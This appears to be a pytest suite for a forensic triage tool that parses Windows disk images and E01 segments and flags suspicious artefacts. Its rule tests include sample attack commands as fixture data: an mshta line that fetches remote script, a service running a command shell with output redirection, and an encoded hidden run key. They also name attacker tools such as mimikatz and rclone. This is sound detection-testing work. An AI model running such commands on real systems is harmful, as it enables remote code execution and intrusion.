"""Disk images and triage collections: Dissect artefacts, rules, embedded event logs, E01 segments."""

import gzip
import json
import os
import subprocess
from pathlib import Path

import pytest

from tests.conftest import put
from elucetic.config import get_settings
from elucetic.evidence import ewf_segments
from elucetic.forensics import artefacts

DATA = Path(__file__).with_name("data") / "dissect"


def add(app_client, case, inbox, name, kind, data=b"\x00" * 4096):
    put(inbox, name, data)
    r = app_client.post(f"/api/cases/{case['id']}/evidence", json={
        "inbox_path": name, "label": f"{kind} {name}", "kind": kind, "source_device": "WKS-WIN732BITA", "analyse": True})
    assert r.status_code == 201, r.text
    return r.json()["id"]


def job(app_client, case, kind):
    return next(j for j in app_client.get(f"/api/cases/{case['id']}/jobs").json() if j["kind"] == kind)


def evidence(app_client, case, ev_id):
    return next(e for e in app_client.get(f"/api/cases/{case['id']}/evidence").json() if e["id"] == ev_id)


def recorded(function):
    return [json.loads(line) for line in gzip.open(DATA / f"{function}.jsonl.gz", "rt") if '"_type": "record"' in line]


def test_triage_collection_end_to_end(app_client, case, inbox):
    ev_id = add(app_client, case, inbox, f"WKS-WIN732BITA-{case['id']}.zip", "triage")
    j = job(app_client, case, "triage_analysis")
    assert j["status"] == "completed", j["error"]

    sysm = evidence(app_client, case, ev_id)["meta"]["system"]
    assert sysm["hostname"] == "WKS-WIN732BITA" and sysm["domain"] == "shieldbase.local"
    assert sysm["os_version"].startswith("Windows 7") and sysm["timezone"] == "America/New_York"
    assert sysm["dissect"] == "3.25.1" and sysm["event_logs"] == 1
    # real Dissect crashes on this real Amcache hive in one plugin: a warning, not a failed analysis
    assert sysm["warnings"] == ["amcache.application_files could not be read, so it is missing from the results "
                                "(the other sources were read). Dissect said: ValueError: invalid literal for int() "
                                "with base 10: '0x7fac0'"]
    assert sysm["artefacts"]["services"] == len(recorded("services"))
    assert sysm["artefacts"]["prefetch"] == len({(r["prefetch"], r["ts"]) for r in recorded("prefetch")}), "one row per run"
    assert sysm["artefacts"]["tasks"] == 2, "task + action records combine into one row per task"

    fs = {f["title"]: f for f in app_client.get(f"/api/cases/{case['id']}/findings").json() if f["evidence_id"] == ev_id}
    titles = set(fs)
    # real artefacts: the SANS-case user ran C:\dllhot.exe, a look-alike of dllhost.exe
    assert fs["dllhot.exe imitates the Windows binary dllhost.exe"]["tier"] == "P1"
    assert fs["Scheduled task \\OneDriveUpdateCheck launches a suspicious command"]["tier"] == "P1"
    assert any("The task is marked hidden" in r for r in fs["Scheduled task \\OneDriveUpdateCheck launches a suspicious command"]["reasons"])
    assert fs["PowerShell history shows credential theft"]["tier"] == "P1"
    assert fs["PowerShell history shows download from the internet"]["tier"] == "P1"
    assert fs["Executable content downloaded: invoice_viewer.exe"]["tier"] == "P2"
    assert fs["2 USB storage device(s) connected"]["tier"] == "P4"
    assert "SECRETPLANS" in " ".join(fs["2 USB storage device(s) connected"]["reasons"])
    noisy = [t for t in titles if t.startswith("Program run from")]
    assert len(noisy) <= 5, f"writable-folder findings must stay focused, got {len(noisy)}"
    # embedded event logs went through Hayabusa
    assert any(f["source"] == "logs" for f in app_client.get(f"/api/cases/{case['id']}/findings").json()
               if f["evidence_id"] == ev_id)
    assert evidence(app_client, case, ev_id)["meta"]["logs"]["files"] == 1

    arts = app_client.get(f"/api/cases/{case['id']}/artefacts?evidence_id={ev_id}&limit=20000").json()
    assert arts["total"] == sum(sysm["artefacts"].values())
    assert set(arts["categories"]) >= {"persistence", "execution", "user_activity", "devices", "accounts"}
    ps = app_client.get(f"/api/cases/{case['id']}/artefacts", params={"kind": "powershell"}).json()
    assert ps["total"] == 6 and all(a["user"] == "Pepper" for a in ps["artefacts"])
    q = app_client.get(f"/api/cases/{case['id']}/artefacts", params={"q": "secretplans"}).json()
    assert {a["kind"] for a in q["artefacts"]} == {"usb", "powershell"}, "the USB volume and the archiving command"

    tl = app_client.get(f"/api/cases/{case['id']}/timeline?kind=artefact&evidence_id={ev_id}&limit=20000").json()
    assert tl["total"] > 1000 and all(e["ts"] for e in tl["events"])
    assert min(e["ts"] for e in tl["events"]) >= "1980", "zero timestamps are not placed on the timeline"

    detail = app_client.get(f"/api/jobs/{j['id']}").json()
    tools = {a["tool"].split()[-1] for a in detail["artifacts"]}
    assert {"runkeys", "services", "prefetch"} <= tools and any(a["tool"].startswith("hayabusa") for a in detail["artifacts"])
    assert app_client.get(f"/api/jobs/{j['id']}/verify").json()["ok"] is True
    actions = [c["action"] for c in app_client.get(f"/api/evidence/{ev_id}/custody").json()]
    assert "triage collection analysed" in actions

    html = app_client.get(f"/api/cases/{case['id']}/report").text
    assert "triage collection analysis" in html and "WKS-WIN732BITA" in html and "Dissect 3.25.1" in html
    assert "dllhot.exe imitates the Windows binary dllhost.exe" in html


def test_disk_image_job_kind_and_audit(app_client, case, inbox):
    ev_id = add(app_client, case, inbox, f"disk-{case['id']}.raw", "disk")
    assert job(app_client, case, "disk_analysis")["status"] == "completed"
    actions = [c["action"] for c in app_client.get(f"/api/evidence/{ev_id}/custody").json()]
    assert "disk analysed" in actions


@pytest.mark.parametrize("name,expect", [
    ("nowindows-{}.raw", "not a disk image at all"),
])
def test_unreadable_evidence_fails_clearly(app_client, case, inbox, name, expect):
    add(app_client, case, inbox, name.format(case["id"]), "disk")
    j = job(app_client, case, "disk_analysis")
    assert j["status"] == "failed" and expect in j["error"] and "no Windows installation" in j["error"]
    assert "disk analysis failed" in [c["action"] for c in app_client.get(f"/api/cases/{case['id']}/custody").json()]


def test_a_drive_without_windows_is_not_a_failure(app_client, case, inbox):
    ev_id = add(app_client, case, inbox, f"datadrive-{case['id']}.raw", "disk")
    j = job(app_client, case, "disk_analysis")
    assert j["status"] == "completed", j["error"]
    assert j["step"].startswith("no Windows on this drive")
    sysm = evidence(app_client, case, ev_id)["meta"]["system"]
    assert sysm["data_drive"] and sysm["findings"] == 0 and sysm["volumes"][0]["fs"] == "ntfs"
    assert len(sysm["warnings"]) == 1 and "no Windows installation" in sysm["warnings"][0]
    html = app_client.get(f"/api/cases/{case['id']}/report").text
    assert "data drive" in html and "does not mean nothing is on it" in html and "unknown host" not in html


@pytest.mark.parametrize("info,locked,expect", [
    ({"os_family": "default", "volumes": [{"fs": "ntfs"}]}, [], True),
    ({"os_family": "default", "volumes": [{"fs": "ntfs"}]}, [{"volume": "x"}], False),  # the key comes first
    ({"os_family": "default", "volumes": [{"fs": None}]}, [], False),
    ({"os_family": "default", "volumes": []}, [], False),  # a zip that is no triage collection
    ({"os_family": "linux", "volumes": [{"fs": "ext"}]}, [], False),
    ({"os_family": "windows", "volumes": [{"fs": "ntfs"}]}, [], False),
])
def test_what_counts_as_a_data_drive(info, locked, expect):
    from elucetic.forensics.disk import _data_drive
    assert _data_drive(info, locked) is expect


def test_a_failing_source_is_a_warning(app_client, case, inbox):
    ev_id = add(app_client, case, inbox, f"badplugin-{case['id']}.zip", "triage")
    assert job(app_client, case, "triage_analysis")["status"] == "completed"
    sysm = evidence(app_client, case, ev_id)["meta"]["system"]
    assert "usb" not in sysm["artefacts"] and any(w.startswith("usb could not be read") and "KeyError" in w for w in sysm["warnings"])


def test_no_event_logs_is_fine(app_client, case, inbox):
    ev_id = add(app_client, case, inbox, f"nologs-{case['id']}.zip", "triage")
    assert job(app_client, case, "triage_analysis")["status"] == "completed"
    item = evidence(app_client, case, ev_id)
    assert item["meta"]["system"]["event_logs"] == 0 and "logs" not in item["meta"]


def test_reanalysis_replaces(app_client, case, inbox):
    ev_id = add(app_client, case, inbox, f"again-{case['id']}.zip", "triage")
    n = app_client.get(f"/api/cases/{case['id']}/artefacts?evidence_id={ev_id}").json()["total"]
    assert app_client.post(f"/api/evidence/{ev_id}/analyse").status_code == 202
    assert app_client.get(f"/api/cases/{case['id']}/artefacts?evidence_id={ev_id}").json()["total"] == n


def test_split_e01_segments_are_taken_in_hashed_and_reverified(app_client, case, inbox):
    stem = f"suspect-{case['id']}"
    parts = {f"{stem}.E01": b"EVF\x09\x0d\x0a\xff\x00" + b"1" * 5000, f"{stem}.E02": b"2" * 4000,
             f"{stem}.E03": b"3" * 3000, f"{stem}.E01.txt": b"acquisition notes"}
    for n, d in parts.items():
        put(inbox, f"img/{n}", d)
    r = app_client.post(f"/api/cases/{case['id']}/evidence", json={
        "inbox_path": f"img/{stem}.E01", "label": "Suspect disk", "kind": "disk", "analyse": False})
    ev_id = r.json()["id"]
    item = evidence(app_client, case, ev_id)
    assert item["status"] == "ready"
    segs = item["meta"]["segments"]
    assert [g["name"] for g in segs] == [f"{stem}.E02", f"{stem}.E03"]
    assert item["size"] == 5008 + 4000 + 3000
    store = get_settings().evidence_dir
    first = store / app_client_stored(ev_id)
    for g in segs:
        p = store / g["stored"]
        assert p.read_bytes() == parts[g["name"]] and p.parent == first.parent
        assert p.name.startswith(first.name.rsplit(".", 1)[0]), "segments sit beside the first one with the same stem"
    assert "evidence segments received" in [c["action"] for c in app_client.get(f"/api/evidence/{ev_id}/custody").json()]
    assert app_client.post(f"/api/evidence/{ev_id}/verify").json()["ok"] is True
    seg2 = store / segs[0]["stored"]
    seg2.chmod(0o644)
    seg2.write_bytes(b"tampered")
    v = app_client.post(f"/api/evidence/{ev_id}/verify").json()
    assert v["ok"] is False and f"{stem}.E02 has changed" in v["detail"]


def app_client_stored(ev_id):
    from elucetic.db import session_scope
    from elucetic.models import EvidenceItem
    with session_scope() as s:
        return s.get(EvidenceItem, ev_id).stored_path


def test_ewf_segment_discovery(tmp_path):
    for n in ["c.E01", "c.E02", "c.E10", "c.E03", "c.EAA", "c.E99", "c.E01.txt", "d.E02", "c.e04", "c.Ex02"]:
        (tmp_path / n).write_text("x")
    assert [p.name for p in ewf_segments(tmp_path / "c.E01")] == ["c.E02", "c.E03", "c.e04", "c.E10", "c.E99", "c.EAA"]
    (tmp_path / "w.Ex01").write_text("x")
    (tmp_path / "w.Ex02").write_text("x")
    assert [p.name for p in ewf_segments(tmp_path / "w.Ex01")] == ["w.Ex02"]
    assert ewf_segments(tmp_path / "c.E02") == [] and ewf_segments(tmp_path / "disk.raw") == []


# ---- rules on constructed artefacts ----------------------------------------------

def row(kind, path="", summary="", details=None, user="", ts=None, category="execution"):
    return {"kind": kind, "category": category, "ts": ts, "summary": summary or path, "path": path, "user": user,
            "details": details or {}}


def titles(rows):
    return {f["title"]: f for f in artefacts.evaluate(rows)}


def test_attacker_tools_from_any_execution_source():
    t = titles([row("amcache", r"C:\Users\bob\AppData\Local\Temp\mimikatz.exe"),
                row("prefetch", "MIMIKATZ.EXE"),
                row("shimcache", r"C:\Tools\rclone.exe"),
                row("bam", r"C:\Program Files\AnyDesk\AnyDesk.exe")])
    mk = t["mimikatz.exe (credential theft tool) was present or executed"]
    assert mk["tier"] == "P1" and set(mk["details"]["sources"]) == {"amcache", "prefetch"}
    assert t["rclone.exe (data exfiltration tool) was present or executed"]["tier"] == "P1"
    assert t["anydesk.exe (remote access software) was present or executed"]["tier"] == "P3"
    assert not any(k.startswith("Program run from") and "mimikatz" in k for k in t), "no duplicate for flagged tools"


def test_service_shell_and_suspicious_run_key():
    t = titles([row("service", r"%COMSPEC%", details={"name": "BTOBTO", "command": r"%COMSPEC% /Q /c echo whoami ^> \\127.0.0.1\C$\__output"}, category="persistence"),
                row("run_key", r"C:\Windows\System32\mshta.exe", details={"name": "upd", "command": r"mshta.exe javascript:a=GetObject('script:http://x/y')"}, category="persistence"),
                row("run_key", r"C:\Program Files\VMware\VMware Tools\VMwareTray.exe", details={"name": "VMware", "command": r"C:\Program Files\VMware\VMware Tools\VMwareTray.exe"}, category="persistence")])
    assert t["Service BTOBTO runs a command shell"]["tier"] == "P1"
    assert t["Run key upd launches a suspicious command"]["tier"] == "P1"
    assert not any("VMware" in k for k in t)


def test_writable_persistence_tiers():
    t = titles([row("run_key", r"C:\Users\bob\AppData\Local\Microsoft\OneDrive\OneDrive.exe", details={"name": "OneDrive", "command": r"C:\Users\bob\AppData\Local\Microsoft\OneDrive\OneDrive.exe /background"}, category="persistence"),
                row("run_key", r"C:\Users\Public\svc.exe", details={"name": "svc", "command": r"C:\Users\Public\svc.exe"}, category="persistence")])
    assert t["Run key OneDrive starts a program from AppData"]["tier"] == "P3"
    assert t["Run key svc starts a program from the Public folder"]["tier"] == "P2"


def test_downloads_and_defender():
    t = titles([row("download", r"C:\Users\bob\Downloads\report.pdf", details={"url": "https://x.com/r.pdf"}),
                row("download", r"C:\Users\bob\Downloads\setup.exe", details={"url": "https://vendor.example/setup.exe"}),
                row("download", r"C:\Users\bob\Downloads\a.hta", details={"url": "http://203.0.113.9/a.hta"}),
                row("defender_exclusions", summary="Defender exclusion: C:\\Users\\Public", details={"value": "C:\\Users\\Public"}, category="security")])
    assert "Executable content downloaded: report.pdf" not in t
    assert "Executable content downloaded: setup.exe" not in t, "HTTPS from a named site is a routine install"
    assert t["1 executable file(s) downloaded over HTTPS from named sites"]["details"]["downloads"] == ["setup.exe from vendor.example"]
    assert t["Executable content downloaded: a.hta"]["tier"] == "P2"
    assert t["Microsoft Defender exclusion: C:\\Users\\Public"]["tier"] == "P2"


def test_downloads_from_file_sharing_sites():
    t = titles([row("download", r"C:\Users\bob\Downloads\invoice.exe", details={"url": "https://transfer.sh/abc/invoice.exe"}),
                row("download", r"C:\Users\bob\Downloads\x.ps1", details={"url": "https://raw.githubusercontent.com/a/b/main/x.ps1"})])
    assert t["Executable content downloaded: invoice.exe"]["tier"] == "P3"
    assert t["Executable content downloaded: x.ps1"]["tier"] == "P3"
    assert not any("named sites" in k for k in t)


# Paths as they appear on a real Windows 11 PC (the live test, user renamed).
INSTALLER_RUNS = [
    r"C:\WINDOWS\TEMP\nst99BC.tmp\AMDBugReportForm.exe", r"C:\WINDOWS\TEMP\nsi9845.tmp\AMDBugReportForm.exe",
    r"C:\Users\bob\AppData\Local\Temp\is-D13OA.tmp\DriverCacheCleaner.exe",
    r"C:\Windows\Temp\{3E9F60E5-5CAE-4177-8074-399E6086781B}\.be\VC_redist.x64.exe",
    r"C:\WINDOWS\TEMP\{72F83B2D-9DFE-4CFB-ADFF-E30D3D1A8097}\AMD_Chipset_Drivers.exe",
    r"C:\Users\bob\AppData\Local\Temp\7z5167EF6C\vgc.exe",
    r"C:\Program Files (x86)\Microsoft\Temp\EUC645.tmp\MicrosoftEdgeUpdate.exe",
    r"C:\Users\bob\AppData\Local\Temp\WinGet\MSYS2.MSYS2.20260927\msys2-x86_64-20260927.exe",
    r"C:\Users\bob\AppData\Local\Temp\DX1161.tmp\infinst.exe",
    r"C:\Users\bob\Downloads\SteamSetup.exe", r"C:\Users\bob\Downloads\UbisoftConnectInstaller.exe",
    r"C:\Users\bob\Downloads\amd-software-adrenalin-edition-26.11.2-minimalsetup-261118_web.exe",
]


def test_installers_are_one_summary_and_other_temp_programs_stay_flagged():
    rows = [row("prefetch", p) for p in INSTALLER_RUNS] + [
        row("prefetch", r"C:\Users\bob\AppData\Local\Temp\orbit-nuclei-6592bb\nuclei.exe"),
        row("shimcache", r"C:\Users\bob\AppData\Local\Temp\a1\payload.exe"),
        row("bam", r"C:\Users\bob\AppData\Local\Temp\b2\payload.exe"),
        row("prefetch", r"C:\Users\bob\Downloads\GPU-Z.2.72.0.exe")]
    f = artefacts.evaluate(rows)
    inst = [x for x in f if x["rule"] == "exec_installers"]
    assert len(inst) == 1 and inst[0]["tier"] == "P4"
    assert len(inst[0]["details"]["programs"]) == len({artefacts._base(p) for p in INSTALLER_RUNS})
    high = {x["title"]: x for x in f if x["rule"].startswith("exec_high_risk")}
    assert set(high) == {"Program run from a Temp folder: nuclei.exe", "Program run from a Temp folder: payload.exe",
                         "Program run from a Downloads folder: gpu-z.2.72.0.exe"}
    assert all(x["tier"] == "P3" for x in high.values())
    assert len(high["Program run from a Temp folder: payload.exe"]["details"]["paths"]) == 2, "one finding per program"


def test_attacker_tool_named_like_an_installer_is_still_caught():
    t = titles([row("prefetch", r"C:\Users\bob\Downloads\setup_mimikatz.exe"),
                row("prefetch", r"C:\Users\bob\AppData\Local\Temp\nsa1B2C.tmp\mimikatz.exe")])
    assert any(v["tier"] == "P1" and "mimikatz" in k.lower() for k, v in t.items())


def test_startup_entries_from_known_locations():
    t = titles([
        row("service", r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe",
            details={"name": "WinDefend", "command": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe"}),
        row("run_key", "", details={"name": "electron.app.U.GG", "command": r"C:\Users\bob\AppData\Local\Programs\U.GG\U.GG.exe --hidden"}),
        row("run_key", "", details={"name": "Updater", "command": r"C:\Users\bob\AppData\Roaming\upd\u.exe"}),
        row("run_key", "", details={"name": "Evil", "command": r"C:\Users\bob\AppData\Local\Programs\x\x.exe -w hidden -enc " + "A" * 30})])
    assert not any("WinDefend" in k for k in t), "Defender's own service is not flagged"
    assert t["1 startup entry for per-user installed programs"]["tier"] == "P4"
    assert t["Run key Updater starts a program from AppData"]["tier"] == "P3"
    assert t["Run key Evil launches a suspicious command"]["tier"] == "P1", "suspicious commands win over the location"


def test_where_labels():
    assert artefacts._where(r"C:\dllhot.exe") == "the root of the drive"
    assert artefacts._where(r"C:\$Recycle.Bin\S-1\x.exe") == "the Recycle Bin"
    assert artefacts._where(r"C:\Users\x\AppData\Local\Temp\a.exe") == "a Temp folder"


@pytest.mark.skipif(not os.environ.get("ELUCETIC_REAL_DISSECT"), reason="set ELUCETIC_REAL_DISSECT=bin dir and ELUCETIC_REAL_IMAGES")
@pytest.mark.parametrize("image", ["triage.zip", "disk.raw", "evidence.E01"])
def test_real_dissect_on_real_images(image, monkeypatch):
    """Real Dissect on real formats: a triage zip, a raw MBR+NTFS disk and an E01 (built from the same artefacts)."""
    from elucetic.forensics import dissect
    bindir, images = Path(os.environ["ELUCETIC_REAL_DISSECT"]), Path(os.environ["ELUCETIC_REAL_IMAGES"])
    s = get_settings()
    for attr, tool in (("dissect_info", "target-info"), ("dissect_query", "target-query"), ("dissect_fs", "target-fs")):
        monkeypatch.setattr(s, attr, str(bindir / tool))
    target = images / image
    info = dissect.info(target)
    assert info["os_family"] == "windows" and info["hostname"] == "WKS-WIN732BITA"
    rows, failed = [], []
    for fn, cat in artefacts.PLUGINS:
        try:
            rows += artefacts.normalise(fn, cat, dissect.query(target, fn))
        except dissect.DissectError:
            failed.append(fn)
    assert failed == ["amcache.application_files"], failed
    t = titles(rows)
    assert "dllhot.exe imitates the Windows binary dllhost.exe" in t
    assert "Scheduled task \\OneDriveUpdateCheck launches a suspicious command" in t
    logs = dissect.copy_event_logs(target, Path(os.environ.get("TMPDIR", "/tmp")) / f"evtx-{image}")
    assert len(logs) == 2
